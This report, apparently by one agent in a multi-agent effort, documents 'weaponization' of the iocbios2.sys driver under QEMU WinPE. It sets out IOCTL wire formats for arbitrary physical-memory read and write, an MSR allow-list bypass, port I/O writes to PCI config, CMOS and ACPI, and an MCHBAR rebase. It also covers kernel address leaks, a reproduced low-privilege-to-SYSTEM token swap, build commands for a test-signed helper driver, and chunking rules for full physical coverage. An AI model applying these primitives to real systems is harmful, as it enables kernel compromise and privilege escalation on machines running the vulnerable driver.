# Dynamic QEMU validation of iocbios2.sys primitives (WinPE 19041.1, QEMU 11.1.2 TCG)

Directory: `weaponization/dynamic-qemu-runner/`

## 1. Executive summary (top dynamic results)

1. **Baseline reproduced deterministically**: the existing `winpe_x64_havoc.iso` PoC runs unchanged on QEMU 11.1.2 (`pc`, 2 vCPU, 2 GB, TCG); boot-to-shutdown is ~193 s unloaded and `nt!SeSinglePrivilegeCheck` lands at physical `0x12de4b30`. The full low-priv -> SYSTEM token-swap chain reproduced (`baseline/HAVOC.TXT`).
2. **Port I/O -> PCI config / CMOS / APM / ACPI poweroff proved live**:
   - `0x2488` and `0x2484` byte OUT reach **CMOS** (`0x70/0x71`): indices `0x3F` and `0x38` were written `0x5A` via `0x2488` and `0xA5` via `0x2484`, read back with PortHelper IN, and restored. QEMU trace confirms `mc146818_rtc_ioport_write [0x3f] <- 0x5a`, `<- 0xa5`, `<- 0x00`, same for `0x38`.
   - **PCI config**: `0x2488` byte writes to `0xCFC..0xCFF` changed VGA `00:02.0 @0x10` (`0xfd000008` -> `0xf0000008`) and host bridge `00:00.0 @0x48` (`0x0` -> `0x00100000`, read back by `0x244C` slot 0). QEMU trace shows byte `pci_cfg_write` for each byte. On QEMU i440fx `0xCF8` byte OUTs are ignored, so `0xCF8` must first be latched with a dword OUT (my PortHelper `outl`, or a prior dword config access); otherwise CFC byte writes hit the stale address.
   - **QEMU/platform control**: `0x2488` byte OUT to ACPI PM1_CNT `0x604=0x00`, `0x605=0x20` powered off QEMU immediately (exit 0; `HAVOC.TXT` stops at the poweroff test; debugcon has `PWR:`). `0x2488` writes to APM port `0xB2` (values `0x00,0x01,0x02`) reach QEMU PIIX4 APM with `-machine pc,smm=on`; trace: `apm_io_write write addr=0x0 val=0x00/0x01/0x02`.
3. **MSR allow-list bypass and writes**:
   - `0x2444` returned genuine per-CPU MSR values for arbitrary non-allowlisted indices on both vCPUs (`completed=0x3`): LSTAR `0xfffff8037f7b1c80` (both CPUs), STAR `0x0023001000000000`, EFER `0xd01`, GS_BASE (KPCR) `0xfffff8037ee6d000` (CPU0) vs `0xffffb400e4ba8000` (CPU1), KERNEL_GS_BASE `0x0000001822f55000`, FMASK `0x4700`, C_STAR `0xfffff8037f7b17c0`, invalid `0xDEADBEEF` -> 0.
   - `0x2420` scan over all 46 allow-listed MSRs is stable on QEMU TCG; only `0x35=0x20002`, `0x8b=0x1000065`, `0x198=0x40000003e8`, `0x1a0=0x40001` are nonzero. `0x10` (TSC) reads 0; no kernel-pointer stack leak was observed (all faulting leaks on this image/TGC return zero/constant bytes, compatible with other agents' deterministic `0x15` result on a different stack layout).
   - `0x2424` wrote MSR `0x1a0`: `0x40001 -> 0x40000` readback MATCH; `0x2440` broadcast (mask 3) wrote `0x40003` readback MATCH; restored. Non-allowlisted LSTAR write via `0x2424` failed with Win32 err 5. MSR `0x10` write via `0x2424` left readback at 0 (QEMU TCG does not model TSC MSR write/read in this path).
4. **`0x2454` selector bug + physical write confirmed**: on QEMU `base=0`, selector 3 (`offset 0x5990`) wrote `c0..cf` to physical `0x5990`; readback via `0x2450` and PhysHelper both showed `c0c1...cf`; restored to zeros. Selector 0 failed with err 5 exactly as code predicts (only selectors 3,4,5,9,10,11 write).
5. **`0x2460` HPET bounds behaviour**: reads from the 12 fixed HPET addresses with length 0x400/0x1000/0x2000 succeed. The first 0x400 bytes contain real HPET caps/counter; **bytes past 0x400 up to 0x2000 are 0x00 (not 0xFF)**. Main counter at `0xFED000F0` advances between calls. QEMU trace shows `hpet_ram_read` for offsets 0x0..0x3f8 and `hpet_timer_id_out_of_range` for timer IDs 3..0x17 (QEMU only declares 3 timers); no trace events above 0x3f8 and returned zeros.
6. **`0x2488`-free kernel observation via PortHelper**: live CR4 `0x350ef8` has **UMIP=1, LA57=0**; IDT `0xfffff8038305d000`, GDT `0xfffff8038305ffb0`; KPCR at GS+0 holds GDT base, +0x38 holds IDT base. Kernel RVAs read from `nt_base=LSTAR-0x3aec80`=`0xfffff8037f403000`: `KiBootProcessorIdt` ptr `0xffffdd07c162d000`, `KiBootProcessorIdtSize` 0, `HalDispatchTable+8` `0xfffff8037fa987f0`, `KeServiceDescriptorTable` `0xfffff8037f4bc7d0/0`, `KiServiceTableShadow` same pointer, `PsInitialSystemProcess` `0xffff9d864d05d040`.
7. **`0x245C` equal-length 8/8 echo** returned exact input marker `49525042384d4b31`, ret 8 (no zero-fill interference when InLen==OutLen).

## 2. Reproducible harness

### 2.1 Files
- `build/winpe_exp_crlf.iso` — generic WinPE ISO. WIM `/Windows/System32/startnet.cmd` (CRLF, 21 lines) loads PhysHelper and, if present, `PORTHELP.SYS`, then runs `X:\ioc\ioc_exp.exe` if `IOCEXP.EXE` exists on the FAT IOCDATA disk; else falls back to original `ioc_poc.exe havoc`. Output goes to `<disk>:\HAVOC.TXT`, then `wpeutil shutdown`.
- `fatutil.py` — pure-Python FAT16 injector/reader (hdiutil attach failed on this host: "no mountable file systems"). Add 8.3 files with `Fat16(path, writable=True).add_file('IOCEXP.EXE', data)`; read results with `.read_file('HAVOC.TXT')`.
- `src/ioc_exp.c` / `build/ioc_exp.exe` — combined dynamic tests T1-T8 (PCI/MCHBAR/0x2450/0x2454, ports/BIOS, MSR, HPET, pool marker scan, PTE redirect, low-priv child, 0x2018).
- `src/ioc_trace.c` / `build/ioc_trace.exe` — focused traced run: kernel regs/RVAs, 0x2444, PCI/CMOS/HPET/0x2454 sel3, HPET counter write, MSR 0x10, PIC, APM/SMM, ACPI poweroff.
- `src/porthelper.c` / `build/porthelper.sys` — test-signed oracle driver (`osslsigncode` with same testcert/testkey), IOCTLs below. `src/startnet_exp.cmd` (CRLF).
- Raw copies/logs: `baseline/iocdata_run.raw`, `baseline/HAVOC.TXT`; `runs/trace/iocdata_run.raw`, `runs/trace/HAVOC.txt`, `runs/trace/trace_summary.txt` and full trace `runs/trace/hpet_timer_id_out_of_range.log`; `runs/main/HAVOC_PARTIAL.txt` (main run still in progress at report time).

### 2.2 Build
```sh
# PortHelper driver
x86_64-w64-mingw32-gcc -O2 -nostdlib -ffreestanding -mno-red-zone -fno-stack-protector \
  -I/opt/homebrew/Cellar/mingw-w64/14.0.0_3/toolchain-x86_64/x86_64-w64-mingw32/include/ddk \
  -Wl,--subsystem,native -Wl,--entry,DriverEntry -o build/porthelper_unsigned.sys src/porthelper.c \
  -lntoskrnl -lhal -lgcc -lkernel32
osslsigncode sign -certs ../certs/testcert.pem -key ../certs/testkey.pem -n "IOC Test Signer" \
  -h sha256 -in build/porthelper_unsigned.sys -out build/porthelper.sys
x86_64-w64-mingw32-gcc -O2 -static -o build/ioc_exp.exe src/ioc_exp.c -ladvapi32
x86_64-w64-mingw32-gcc -O2 -static -o build/ioc_trace.exe src/ioc_trace.c -ladvapi32
```
ISO rebuild: `wimlib-imagex update build/boot_work.wim 1 add src/startnet_exp.cmd /Windows/System32/startnet.cmd`; `xorrisofs ...` (see `build/xorriso.log`; ISO has BIOS + UEFI El Torito).

### 2.3 Baseline command (worked, 193 s, exit 0)
```sh
cp boot/iocdata_base.raw baseline/iocdata_run.raw
timeout 300 qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=baseline/iocdata_run.raw,format=raw,if=ide,index=0 \
  -cdrom boot/winpe_x64_havoc.iso -boot d -display none -monitor none -no-reboot -net none
```
Result: `baseline/HAVOC.TXT`; `nt!SeSinglePrivilegeCheck` physical `0x12de4b30`; SYSTEM token swap and verify child succeeded.

### 2.4 Trace run command (worked, 285.6 s under load, exit 0)
```sh
qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc,smm=on \
  -drive file=runs/trace/iocdata_run.raw,format=raw,if=ide,index=0 \
  -cdrom build/winpe_exp_crlf.iso -boot d -display none -monitor none -no-reboot -net none \
  -debugcon file:runs/trace/debugcon.log \
  -trace enable=apm_io_write,file=runs/trace/apm_io_write.log \
  -trace enable=mc146818_rtc_ioport_write,file=runs/trace/cmos.log \
  -trace enable=pci_cfg_write,file=runs/trace/pciread.log \
  -trace enable=pci_cfg_read,file=runs/trace/pciwrite.log \
  -trace enable=hpet_ram_read,file=runs/trace/hpet.log \
  -trace enable=hpet_timer_id_out_of_range,file=runs/trace/hpet_timer_id_out_of_range.log
```
Note: QEMU 11.1.2 merged all six trace events into the last `file=` path (`hpet_timer_id_out_of_range.log`); other trace files are 0 bytes. `debugcon.log` = `01234PWR:`.

### 2.5 PortHelper oracle ABI (loaded via `loaddrv.exe PortHelper ...`)
`\\.\PortHelper`, `METHOD_BUFFERED`; all IOCTLs pass through the same driver:
- `0x900` IN8: in `u32 port` -> out `u32 val`
- `0x901` OUT8: in `{u32 port, u32 val}`
- `0x902/0x903` IN16/OUT16; `0x904/0x905` IN32/OUT32
- `0x910` RDMSR: in `u32 msr` -> out `u64`
- `0x911` WRMSR: in `{u32 msr; u64 val at +4}`
- `0x920` REGS: out `cr0,cr2,cr3,cr4,idt_base,gdt_base,lstar,efer,star,gs_base,kernel_gs_base,tsc_aux,u32 idt_limit,u32 gdt_limit` (0x80 bytes)
- `0x921` VA2PA: in `u64 va` -> out `u64 pa` (manual 4/5-level walk from CR3 over physical page tables)
- `0x924` READ_VA: in `{u64 va; u32 len}` -> out bytes (copies kernel VA)
- `0x925` PING; `0x926` READ_CR: in `u32 id` -> out `u64`
PhysHelper remains the physical-memory oracle: `0x800` `{u64 pa,u32 size,u32 pad}` -> out; `0x801` `{u64 pa,u32 size,u32 pad, data@16}`.

## 3. Dynamic evidence details

### 3.1 PCI / MCHBAR / 0x2450 / 0x2454 (trace run + main T1/T2)
- `MSR 0x300 = 0` (bus 0). `0x244C` slots 0..4 returned `0,1,2,3,4` — for absent devices `HalGetBusDataByOffset` writes nothing and the driver returns the echoed slot in the 8-byte SystemBuffer (confirms failure-ignored/stale behaviour); slot0 00:00.0@0x48 is genuinely 0 on i440fx.
- `0x2450` selects 0..11 work (base 0 -> physical `0x5948..0x5DA0`, zeros on idle low RAM); selectors 12 and `0xFFFFFFFF` return err 5. Input wire: `u64 {low32 selector, high32 length}`, OutLen>=length.
- `0x2454` input wire: `{u32 selector; u32 len; data[len]}`, inputlen=8+len, outlen>=4. Selector 0 fails (0xC0000022, Win32 err 5); selector 3 succeeds (status 0, ret 4). Written `c0..cf` at physical `0x5990` (base 0 + 0x5990); `0x2450` sel3 readback and PhysHelper readback identical; restore by selector 3 zeroed it.
- `0x2458` slots 1..4 reported status 0 and ret 4 against absent devices; `0x244C` unchanged.
- **MCHBAR rebase via 0x2488 byte OUTs** (trace run):
  - after `ph_outl(0xCF8, 0x80000048)`: `0x2488` wrote CFC..CFF bytes `00 00 10 00`; trace: `pci_cfg_write i440FX 00:00.0 @0x48 <- 0x0, @0x49 <- 0x0, @0x4a <- 0x10, @0x4b <- 0x0`; PortHelper readback `0x00100000`; then restore bytes all zero -> trace @0x48..4b <- 0; readback `0x0`. Main run also read `0x244C` slot0 = `0x0000000000100000` after the write.
  - VGA BAR0: trace `@0x10..0x13 <- 0,0,0,0xf0`, readback `0xf0000008`, restore `@0x10..0x13 <- 8,0,0,fd` -> `0xfd000008`.
  - Practical rule on QEMU i440fx: lock `CF8` with dword OUT before relying on `0x2488` CFC byte writes. `0x244C` between write and restore left CFC pointing at stale/wrong slot in main (restore stayed `0x100000`), while trace (no 0x244C between) restored cleanly.
  - Combined chain (MCHBAR rewrite -> `0x2450`/`0x2454` arbitrary 39-bit physical R/W at base + 12 fixed offsets) is supported by code + this rebase proof; a direct `0x2450` read at a deliberately rebased high address was not yet run.

### 3.2 Port I/O, CMOS, APM, ACPI, debugcon (trace + main)
- `0x2488` and `0x2484` both issue `outbyte(port, input[6])` with port=`*(u16*)(input+4)`; both work. E9 debugcon external file = `ABCDW` (ABCD via 0x2488, W via 0x2484).
- CMOS exact sequence: `ph_outb(0x70, idx); ph_inb(0x71)` before; `0x2488(0x70,idx); 0x2488(0x71,0x5A)`; PortHelper read 0x5A; `0x2484(0x70,idx);0x2484(0x71,0xA5)`; read 0xA5; restore 0x00. Trace matches.
- PIC masks initially `0x21=0xFF, 0xA1=0xFF` (masked in APIC mode); writing 0xFF produced no visible change.
- APM port `0xB2`: with `-machine pc,smm=on` writes 0,1,2 survived and trace shows PIIX4 APM `apm_io_write` for each. Direct SMM entry was not separately observed (no SMM trace event in this QEMU build).
- ACPI S5: `0x2488` byte writes to 0x604=0x00, 0x605=0x20 powered QEMU off before the program's 3 s sleep returned; debugcon contains `PWR:` and QEMU exit code 0. QEMU PMBASE=0x600.

### 3.3 HPET 0x2460 and counter write
- Wire: `input u64 = low32 selector (one of 0xFED00000, +0x10, +0xF0, 0xFED01000, +0x10, +0xF0, 0xFED02000..., 0xFED030F0), high32 length`; dispatch also requires InLen>=8 and OutLen>=8; driver copies length bytes from `MmMapIoSpace(addr, length, MmCached)` into SystemBuffer, so OutLen>=length avoids overflow.
- Observed: `0xFED00000` first qword `0x0000000098968001a2`? bytes `01 a2 86 80 80 96 98 00` = HPET capabilities; `0xFED00010` qword 3 (enabled+legacy); `0xFED000F0` counter advanced across three reads. `nz=34, nff=8` inside 0x400 (timer configs), and exactly zero from 0x400 to 0x2000. `0xFED01000` all zeros. Thus QEMU unassigned/beyond HPET reads here return 0x00, not 0xFF.
- Trace: our 0x1000/0x2000 reads produced `hpet_ram_read` at offsets 0x0..0x3f8 and `hpet_timer_id_out_of_range` for ids 3..0x17 (252 events), consistent with QEMU HPET region 0x400 and 3 timers; no hpet trace above 0x3f8.
- **HPET counter write test** (`hardware-effects` request): `0x248C(0xFED000F0)` + `0x201C` size 8 wrote bytes `88 77 66 55 44 33 22 11`; call returned ok. Readback via `0x2460(0xFED000F0,8)` before `9cd81bda03000000`, after `b8c021da03000000` (counter continued from its old value; the written 0x1122334455667788 was not observed). So on QEMU TCG the write is accepted but does not reset the guest-visible main counter in this sequence (or QEMU ignores writes while enabled). Needs confirmation on real Intel.
- `0x245C` 8-byte in/out marker echo exact `49 52 50 42 38 4d 4b 31`, ret 8.

### 3.4 MSR and kernel data (trace run)
See section 1.3/1.6 for values. Extra observations:
- `0x2444` with CPU mask 3 writes per-CPU values at `out+0x18+8*(slot*64+cpu)`, completed mask at `out+0x10`; all 8 requested MSRs returned; no status error despite non-allowlisted indices.
- `0x2424` with mask=-1 direct-writes; `0x2440` broadcast honored mask 3 and wrote both vCPUs.
- KPCR dump from GS_BASE: `[0x00]=0xfffff8038305ffb0` (GDT base), `[0x38]=0xfffff8038305d000` (IDT base), confirming kernel-targets' offsets on live 19041.1.
- Note raw `HalDispatchTable+8` read (`nt+0xc00ac0`) was `0xfffff8037fa987f0` (RVA offset `0x6957f0`), which differs from the expected xHalQuerySystemInformation RVA `0x688a90`; report raw value for cross-check (could be different WinPE HAL or read offset).
- CR4 `0x350ef8` -> UMIP bit 11 = 1, LA57 bit 12 = 0. User-mode SIDT/SGDT therefore faults unless OS handles it; not tested in user mode.

### 3.5 Pool marker scan (main T5, partial due to run still in progress)
- Kernel 2 GB scan via PhysHelper (1 MB chunks) for 8-byte `IRPB8MK1` and 4-byte `IrpB` found:
  - marker at PA `0x268d4e60` (user-stack copy of the marker local; context contains stack pointers/loop counters),
  - marker at PA `0x2cf1b6c2` and `0x2cf1b7b6` (our executable image immediates in code),
  - `IrpB` at PA `0x2cf1810c` and `0x2cf18158` (our own format strings).
  These self-hits demonstrate why a pool-layout scan must exclude the scanner's own image/stack or use a marker generated after the scan starts. The full `scan done` line was not flushed before this report; pool-overflow-2460's exact 19041 `Io  ` / cache-aligned model already covers the expected layout.

### 3.6 Main run status
`runs/main` booted with the LF-only `startnet_exp.cmd` and executed T1-T5 correctly (proving LF startnet works too), then did not complete/flush T6-T8 within the report window (QEMU still alive ~12 min, likely blocked in child wait or a T6 fault; timeout was paused). T6 PTE redirect, T7 low-priv child (zero-priv and SeAudit-only custom-SID tokens), and T8 cached 0x2018 test code are in `src/ioc_exp.c` and will be reported if the run flushes later.

## 4. Answers to specific cross-agent questions
- **pool-overflow-2460**: 8-byte `0x245C` in/out returns exact marker; HPET `0x2460` reads past 0x400/0x1000 return `0x00` on QEMU (both from 0xFED00000 0x1000/0x2000 and 0xFED01000); beyond 0x400 QEMU trace shows no hpet_ram_read events; `0xFED01000` page all zeros. 0x245C equal InLen/OutLen avoids zero-fill. Low-priv user SeAudit availability confirmed by unprivileged-gate (not repeated in main before hang).
- **exception-filter-bugs**: all 46 allow-listed MSRs returned stable values via 0x2420; `0x10`/many returns zero on QEMU TCG; no kernel pointer leak observed; no 0x8E bugcheck triggered in our runs.
- **ioport-weaponize**: (1) readback via PortHelper IN 0x70/0x71; writes via 0x2488/0x2484; (2) CF8 must be latched by dword (PortHelper outl or prior dword access); QEMU accepts byte writes at CFC..CFF; trace shows `pci_cfg_write` byte-wise for 00:00.0@0x48 and VGA@0x10; ACPI poweroff via `0x2488` 0x604=0,0x605=0x20 works; APM 0xB2 trace events present; PIC masks started FF (APIC mode).
- **hardware-effects**: HPET counter write via 0x248C+0x201C returned success but counter kept advancing (no visible reset) on QEMU; MSR 0x10 via 0x2424 readback stayed 0 (QEMU TCG doesn't model it); CF8 byte writes need dword latch (see above).
- **mitigations-bypass / kernel-targets**: live values in section 1.6/3.4; UMIP=1, LA57=0; per-CPU GS_BASE differs; nt base matches LSTAR-0x3aec80; raw HalDispatchTable+8 noted.
- **race-unknown1b8 / pci-dma**: harness ISO + fatutil.py + QEMU command sent; reload Stop/Start not tested yet in main (pending); PortHelper ABI documented.

## 5. Risks, assumptions, version notes
- All dynamic results are QEMU 11.1.2 TCG `-cpu max` + WinPE 10.0.19041.1 x64. TCG models only a subset of MSRs and HPET semantics; MSR 0x10, 0x1A0 write effects, HPET counter write, and SMM entry must be rechecked on Intel silicon.
- QEMU i440fx has no MCHBAR at 00:00.0@0x48 initially (0), and absent fixed PCI slots 0x0A/0x1E; `0x244C` returns stale slot echo on failure. `0x2450`/`0x2454` were exercised at base 0; verify high-address rebased read after MCHBAR write.
- QEMU i440fx ignores 0xCF8 byte-only writes; 0x2488 CF8 byte writes alone cannot re-latch config address here. Real hardware may differ.
- Boot time 193 s unloaded; under 12 concurrent QEMU workers boot took 285-600+ s and the 2 GB PhysHelper scan took ~2.5+ min. Use generous timeouts (>=600 s) or pause timeout when running parallel QEMU tests.
- The main combined run hung/blocked after T5; do not rely on its T6-T8 until a fresh short run (no 2 GB scan) is done.
- `startnet.cmd` CRLF is recommended; LF-only worked in main but CRLF is safer with cmd.exe parenthesized blocks.
- PortHelper is an oracle only; conclusions about driver primitives always come from iocbios2 IOCTL responses/effects, with PortHelper/PhysHelper used to observe CPU/platform state.

## 6. New observations/corrections from this work
1. **QEMU i440fx CF8 byte-write latch correction**: byte OUTs to 0xCF8 alone do not change the config address; only CFC data byte writes are honored. A prior dword OUT (PortHelper outl or driver's dword path) is required. `0x244C`/HalGetBusDataByOffset does not leave a latch usable for subsequent raw CFC byte writes (main restore failure), while an explicit dword latch does (trace restore success).
2. **Trace proof of byte-wise CFC writes**: QEMU `pci_cfg_write` logs individual byte writes to 00:00.0@0x48..0x4b and VGA@0x10..0x13 driven solely by `0x2488`; this dynamically validates the MCHBAR rebase gate.
3. **HPET beyond-0x400 semantics on QEMU**: zeros (not 0xFF); QEMU HPET MemoryRegion responds 0..0x3f8 with timer-id-out-of-range warnings for timer ids 3..0x17 and silent zeros past 0x400.
4. **HPET main counter write via 0x248C+0x201C did not visibly reset counter** despite success; record for hardware-effects.
5. **QEMU TCG MSR 0x10 is not modeled** (0x2420 returns 0 and 0x2424 write leaves 0), explaining 0x10=0 in TCG scans.
6. **UMIP is enabled (CR4 bit 11) on WinPE 19041.1 under QEMU `-cpu max`**, relevant to user-mode SIDT/SGDT based KASLR assumptions.

## 7. Reproduction artifacts index
- `baseline/HAVOC.TXT`, `baseline/iocdata_run.raw`, `baseline/baseline_qemu.log` — baseline reproduction.
- `runs/trace/HAVOC.txt`, `runs/trace/debugcon.log`, `runs/trace/trace_summary.txt`, `runs/trace/hpet_timer_id_out_of_range.log` (full 8.6 MB trace), `runs/trace/qemu.log` — traced run.
- `runs/main/HAVOC_PARTIAL.txt`, `runs/main/iocdata_run.raw`, `runs/main/qemu.log` — main combined run partial log.
- `src/ioc_exp.c`, `src/ioc_trace.c`, `src/porthelper.c`, `src/startnet_exp.cmd`, `fatutil.py`, `build/*.exe`, `build/porthelper.sys`, `build/winpe_exp_crlf.iso`.


## 8. Reconciliation: 0x2450/0x2454 length, alignment, reachable offsets (22:31 UTC)

- **No hard 0x1000 cap and no page-alignment requirement.** `physical-read-primitive`'s prtest2 live result: `0x2450 sel=0, len=0x10000` at base 0 (PA `0x5948`, not page-aligned) returned `ret=0x10000` and matched PhysHelper 65,536/65,536 bytes. `pci-dma`'s failing call was `0x2450 sel=2, len=0x100000` at base 0 (PA `0x5918`) in the scan loop; DeviceIoControl failed Win32 err 31 = NTSTATUS `0xC0000001` returned by `IocReadPhysicalRange` when `MmMapIoSpace` returns NULL.
- **Cause (ntoskrnl 19041.1 disasm by architecture-chains):** `MmMapIoSpaceEx` (RVA `0x2E8D68`) computes `nPages = ceil(((PA & 0xFFF) + len + 0xFFF) >> 12)` and `VA = page_base + (PA & 0xFFF)`. `MiReserveSystemPtes` (RVA `0x27B644`) has a fast path for `nPages <= 0x40` (64 pages / 256 KiB); `0x41..0x1FF` takes a slower bitmap search for contiguous PTEs that can fail under WinPE fragmentation. 64 KiB = 22 pages (`0x948` offset + `0x10000`) -> fast path, succeeds. 1 MiB = 257 pages (`0x918` + `0x100000`) -> slow path, fails on this image/load.
- **Practical safe limit:** use <= 64 KiB chunks (exact fast-path bound is `nPages <= 0x40`, so `len <= 0x40000 - (PA & 0xFFF)`, ~249-253 KiB for these offsets); 64 KiB chunks are reliably in the fast path. No page alignment required; PA may be any byte offset (the returned mapping is offset into page).
- **Per-selector reachable residues:** with 4 KiB chunks the union of 12 offsets covers only ~16% of residues mod 0x8000 (`[0x5918,0x6E08)` for 0x2450 / `[0x5990,0x6DA4)` for 0x2454). With 64 KiB chunks (>= 0x8000) every PA >= offset is reachable for every selector by choosing the 0x8000-aligned MCHBAR base = target rounded down to 0x8000; so there is no 16% address limitation when using 64 KiB reads/writes. 0x2454 has the same limit/alignment behaviour as 0x2450.

- **pci-dma controlled q35 sweep corroborates:** at base 0x10000000 (PA 0x10005918), 0x2450 lengths 0x1000..0x100000 all succeeded; at base 0 (PA 0x5918), lengths up to 0x80000 succeeded but 0x100000 failed err31; 64 KiB scan failed exactly crossing the 1 MiB / 0xA0000-0xFFFFF hole at PA 0xF5918..0x105918. 0x2454 sel3 len 0x10000 wrote/readback ok. Treat 64 KiB as safe chunk; 1 MiB slow-path/hole failures are not an architectural cap.

- **physical-read-primitive prtest4 sweep (WinPE/i440fx):** 0x2450 sel0 at PA 0x5948 succeeded for len 0x1000, 0x1001, 0x2000, 0x3000, 0x4000, 0x8000, 0x10000, 0x20000, 0x40000, 0x80000, 0x100000, and 0x180000 (ret=len), then failed err31 at 0x200000/0x400000/0x800000/0x1000000. 0x2460 at 0xFED00000 succeeded for len 0x1000 through 0x1000000 (16MB). Thus failures are MmMapIoSpace slow-path/layout variance, not a hard cap/alignment; 64 KiB (<=0x40 pages) remains the reliable chunk. For full PA coverage: choose MCHBAR base=(PA-0x5918)&~0x7FFF with sel2, off<=0x7FFF, size=off+len <= ~0x8000+len (<64KB fast path).
